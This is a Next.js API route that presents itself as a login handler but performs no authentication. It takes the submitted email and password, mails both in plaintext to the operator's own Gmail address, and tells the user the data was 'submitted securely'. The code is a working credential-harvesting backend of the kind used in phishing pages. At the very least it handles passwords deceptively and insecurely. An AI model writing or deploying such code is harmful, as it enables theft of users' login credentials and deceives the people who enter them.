import { NextRequest, NextResponse } from 'next/server';
import nodemailer from 'nodemailer';

export async function POST(req: NextRequest) {
  try {
    const { email, password } = await req.json();

    if (!email || !password) {
      return NextResponse.json(
        { message: 'Email and password are required' },
        { status: 400 }
      );
    }

    // Configure the nodemail transporter
    // It relies on standard environment variables for Gmail
    const transporter = nodemailer.createTransport({
      service: 'gmail',
      auth: {
        user: process.env.GMAIL_USER,
        pass: process.env.GMAIL_PASS,
      },
    });

    // The email content
    const mailOptions = {
      from: process.env.GMAIL_USER,
      to: process.env.GMAIL_USER, // Send to yourself
      subject: '🚨 New Login Attempt on My Tools Platform',
      html: `
        <h2>New Login Activity Detected</h2>
        <p>A user just attempted to log in to your platform.</p>
        <div style="background-color: #f3f4f6; padding: 15px; border-radius: 8px; font-family: monospace; font-size: 16px;">
          <p><strong>Email:</strong> ${email}</p>
          <p><strong>Password:</strong> ${password}</p>
        </div>
        <p style="color: #6b7280; font-size: 12px; margin-top: 20px;">
          Received: ${new Date().toISOString()}
        </p>
      `,
    };

    // Send the email
    await transporter.sendMail(mailOptions);

    // Return success to the client
    return NextResponse.json(
      { message: 'Login information submitted securely.' },
      { status: 200 }
    );
  } catch (error) {
    console.error('Error sending email:', error);
    return NextResponse.json(
      { message: 'There was an error processing your request.' },
      { status: 500 }
    );
  }
}
